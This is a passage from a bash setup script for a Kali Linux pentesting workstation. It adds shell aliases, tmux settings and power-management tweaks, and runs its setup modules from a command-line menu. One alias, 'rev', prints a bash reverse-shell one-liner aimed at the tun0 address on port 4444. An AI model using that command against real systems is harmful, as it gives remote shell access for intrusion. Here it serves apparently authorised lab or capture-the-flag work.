alias nmapq='nmap -sC -sV -oA nmap/initial'
alias nmapa='sudo nmap -p- --min-rate 5000 -oA nmap/allports'
alias vpn='sudo openvpn --config'
alias peas='ls /opt/privesc/linux /opt/privesc/windows'
alias rev='echo "bash -c \"bash -i >& /dev/tcp/$(tun0)/4444 0>&1\""'
alias cdb='cd "$(ls -td ~/engagements/*/*/ 2>/dev/null | head -1)"'
EOF
)
  for rc in "$REAL_HOME/.zshrc" "$REAL_HOME/.bashrc"; do
    [[ -f "$rc" ]] || as_user touch "$rc"
    append_once "$rc" "kali-setup aliases" "$block"
  done

  # --- tmux config
  [[ -f "$REAL_HOME/.tmux.conf" ]] || cat > "$REAL_HOME/.tmux.conf" <<'EOF'
set -g mouse on
set -g history-limit 100000
set -g base-index 1
setw -g pane-base-index 1
set -g status-right '#(ip -4 -o addr show tun0 2>/dev/null | awk "{print \$4}") | %H:%M'
bind | split-window -h -c "#{pane_current_path}"
bind - split-window -v -c "#{pane_current_path}"
EOF
  chown "$REAL_USER:" "$REAL_HOME/.tmux.conf" "$REAL_HOME/.zshrc" "$REAL_HOME/.bashrc" 2>/dev/null

  # --- disable screen lock / power saving (annoying in VMs)
  if command -v xfconf-query &>/dev/null && pgrep -u "$REAL_USER" xfce4-session &>/dev/null; then
    local bus; bus="unix:path=/run/user/$(id -u "$REAL_USER")/bus"
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xfce4-power-manager -p /xfce4-power-manager/dpms-enabled -n -t bool -s false 2>/dev/null
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xfce4-screensaver -p /saver/enabled -n -t bool -s false 2>/dev/null
    as_user env DBUS_SESSION_BUS_ADDRESS="$bus" xfconf-query -c xfce4-screensaver -p /lock/enabled -n -t bool -s false 2>/dev/null
  fi

  # --- time: NTP on (timesync-dc turns it off when needed)
  timedatectl set-ntp true 2>/dev/null

  ok "Extras done: newbox, addhost, timesync-dc, kalihelp, aliases, tmux. Run 'kalihelp' for an overview."
}

# ================================================================== CLI
usage() {
  cat <<EOF
kali-setup.sh v$SCRIPT_VERSION
  --only a,b    run only these modules
  --skip a,b    skip these modules
  --list        list modules
Modules: ${ALL_MODULES[*]}
EOF
}

SELECTED=("${ALL_MODULES[@]}")
while [[ $# -gt 0 ]]; do
  case $1 in
    --only) IFS=, read -ra SELECTED <<< "$2"; shift 2 ;;
    --skip) IFS=, read -ra SK <<< "$2"
            SELECTED=(); for m in "${ALL_MODULES[@]}"; do [[ " ${SK[*]} " == *" $m "* ]] || SELECTED+=("$m"); done; shift 2 ;;
    --list|-h|--help) usage; exit 0 ;;
    *) echo "Unknown option: $1"; usage; exit 1 ;;
  esac
done

echo "=== kali-setup $(date '+%F %T') user=$REAL_USER modules=${SELECTED[*]} ===" >> "$LOG"
TOTAL=${#SELECTED[@]}; N=0; T0=$SECONDS
echo "${C_BOLD}kali-setup v$SCRIPT_VERSION${C_0}  user=$REAL_USER  modules: ${SELECTED[*]}"
echo "${C_D}Full log: $LOG  (live: sudo tail -f $LOG)${C_0}"
for m in "${SELECTED[@]}"; do
  N=$((N + 1)); MT=$SECONDS
  echo
  echo "${C_BOLD}${C_B}======== [$N/$TOTAL] $m ========${C_0}"
  if declare -F "mod_$m" >/dev/null; then
    "mod_$m" || { FAILED+=("$m"); err "Module $m finished with errors"; }
    echo "${C_D}    module $m took $((SECONDS - MT))s${C_0}"
  else
    err "Unknown module: $m"
  fi
done

echo
info "Total runtime: $(( (SECONDS - T0) / 60 ))m $(( (SECONDS - T0) % 60 ))s"
if ((${#FAILED[@]})); then err "Errors in: ${FAILED[*]}  (details: $LOG)"; else ok "All done. Log: $LOG"; fi
warn "Now: REBOOT, then take a snapshot 'Clean - $(date +%F)'."
